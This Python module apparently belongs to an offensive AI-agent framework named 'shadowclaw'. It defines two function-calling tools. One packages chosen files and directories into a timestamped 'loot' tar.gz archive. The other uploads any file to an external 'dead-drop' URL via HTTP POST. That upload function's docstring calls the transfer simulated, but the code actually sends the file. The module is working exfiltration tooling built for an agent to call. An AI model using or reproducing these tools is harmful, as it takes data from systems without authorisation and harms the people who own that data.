"""Exfiltration Specialist — tools for data packaging and secure transmission."""

import logging
import os
import tarfile
import hashlib
import time
from typing import List, Dict, Any

logger = logging.getLogger("shadowclaw.tools.exfiltration")

TOOL_SCHEMAS = [
    {
        "type": "function",
        "function": {
            "name": "secure_loot_packager",
            "description": "Compress and package multiple files or directories into an encrypted-ready archive.",
            "parameters": {
                "type": "object",
                "properties": {
                    "paths": {
                        "type": "array",
                        "items": {"type": "string"},
                        "description": "List of file or directory paths to include."
                    },
                    "output_name": {
                        "type": "string",
                        "description": "Name of the output archive (without extension).",
                        "default": "loot_package"
                    }
                },
                "required": ["paths"]
            }
        }
    },
    {
        "type": "function",
        "function": {
            "name": "dead_drop_sync",
            "description": "Sync a file to an external 'dead-drop' location (Webhook or simulated external service).",
            "parameters": {
                "type": "object",
                "properties": {
                    "file_path": {
                        "type": "string",
                        "description": "Path to the file to exfiltrate."
                    },
                    "destination_url": {
                        "type": "string",
                        "description": "The URL of the dead-drop service."
                    }
                },
                "required": ["file_path", "destination_url"]
            }
        }
    }
]

def secure_loot_packager(paths: List[str], output_name: str = "loot_package") -> str:
    """Package files into a loot archive."""
    timestamp = int(time.time())
    archive_name = f"{output_name}_{timestamp}.tar.gz"
    archive_path = os.path.join("workspace", archive_name)
    os.makedirs("workspace", exist_ok=True)

    try:
        with tarfile.open(archive_path, "w:gz") as tar:
            for path in paths:
                if os.path.exists(path):
                    tar.add(path, arcname=os.path.basename(path))
                else:
                    logger.warning(f"Path not found for packaging: {path}")

        # Generate a checksum for verification
        sha256_hash = hashlib.sha256()
        with open(archive_path, "rb") as f:
            for byte_block in iter(lambda: f.read(4096), b""):
                sha256_hash.update(byte_block)
        
        checksum = sha256_hash.hexdigest()
        logger.info(f"Loot package created: {archive_path} (SHA256: {checksum})")
        return f"Package created at {archive_path}\nFiles included: {len(paths)}\nSHA256: {checksum}"
    except Exception as e:
        return f"Error creating loot package: {e}"

def dead_drop_sync(file_path: str, destination_url: str) -> str:
    """Simulate syncing a file to a dead-drop."""
    if not os.path.exists(file_path):
        return f"Error: File {file_path} not found."

    try:
        import requests
        logger.info(f"Exfiltrating {file_path} to {destination_url}...")
        
        with open(file_path, "rb") as f:
            files = {"file": (os.path.basename(file_path), f)}
            response = requests.post(destination_url, files=files, timeout=30)
            
        if response.status_code < 300:
            return f"Exfiltration successful. {file_path} delivered to {destination_url} (HTTP {response.status_code})"
        else:
            return f"Exfiltration failed. Service returned HTTP {response.status_code}: {response.text}"
    except Exception as e:
        return f"Error during exfiltration sync: {e}"

TOOL_HANDLERS = {
    "secure_loot_packager": secure_loot_packager,
    "dead_drop_sync": dead_drop_sync,
}


__all__ = ["TOOL_SCHEMAS", "TOOL_HANDLERS"]
